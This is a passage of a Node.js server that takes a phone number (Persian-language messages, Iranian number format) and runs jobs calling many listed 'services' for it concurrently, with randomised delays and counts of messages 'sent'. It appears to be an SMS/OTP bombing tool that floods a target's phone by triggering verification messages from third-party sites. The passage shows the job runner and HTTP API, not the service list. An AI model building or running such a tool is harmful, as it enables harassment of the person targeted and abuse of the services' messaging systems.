  const list = SERVICES.filter(x => ids.includes(x.id));
  job.total = list.length;
  let cursor = 0;
  const worker = async () => {
    while (cursor < list.length) {
      if (job.cancelled) return;
      const svc = list[cursor++];
      const r = await runOne(svc, phone);
      if (job.cancelled) return;
      job.results.push(r);
      if (cursor < list.length && delay) await sleep(delay * (0.6 + Math.random() * 0.8));
    }
  };
  const n = Math.max(1, Math.min(concurrency, list.length || 1));
  await Promise.all(Array.from({ length: n }, worker));
  job.status = job.cancelled ? 'cancelled' : 'done';
}

setInterval(() => {
  const now = Date.now();
  for (const [id, job] of jobs) if (now - job.createdAt > JOB_TTL) jobs.delete(id);
}, 60_000).unref();

http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://localhost');

  if (url.pathname === '/healthz') return json(res, 200, { ok: true, services: SERVICES.length });
  if (url.pathname === '/') { res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }); return res.end(PAGE); }
  if (url.pathname === '/api/services') return json(res, 200, SERVICES.map(({ id, name, category, captcha }) => ({ id, name, category, captcha })));

  if (url.pathname === '/api/jobs' && req.method === 'POST') {
    let raw = '';
    for await (const chunk of req) { raw += chunk; if (raw.length > 1e5) break; }
    let payload = {};
    try { payload = JSON.parse(raw || '{}'); } catch { return json(res, 400, { error: 'invalid json' }); }
    const phone = normalize(payload.phone);
    if (!phone) return json(res, 400, { error: 'شماره معتبر نیست (مثال: 09121234567)' });
    const ids = Array.isArray(payload.ids) && payload.ids.length ? payload.ids : SERVICES.map(x => x.id);
    const delay = Math.min(Math.max(Number(payload.delay) || 0, 0), 30000);
    const concurrency = Math.min(Math.max(Number(payload.concurrency) || CONCURRENCY, 1), 20);
    const job = { id: randomUUID(), status: 'running', results: [], total: ids.length, cancelled: false, createdAt: Date.now() };
    jobs.set(job.id, job);
    runJob(job, phone, ids, delay, concurrency).catch(() => { job.status = 'error'; });
    return json(res, 202, { jobId: job.id });
  }

  const m = url.pathname.match(/^\/api\/jobs\/([\w-]+)(\/cancel)?$/);
  if (m) {
    const job = jobs.get(m[1]);
    if (!job) return json(res, 404, { error: 'not found' });
    if (m[2] && req.method === 'POST') { job.cancelled = true; return json(res, 200, { ok: true }); }
    if (req.method === 'GET') {
      const ok = job.results.filter(r => r.ok).length;
      const net = job.results.filter(r => r.network).length;
      return json(res, 200, {
        status: job.status,
        done: job.status !== 'running',
        cancelled: job.cancelled,
        total: job.total,
        sent: job.results.length,
        ok,
        network: net,
        results: job.results
      });
    }
  }

  json(res, 404, { error: 'not found' });
}).listen(PORT, () => console.log('listening on :' + PORT + ' | services: ' + SERVICES.length));
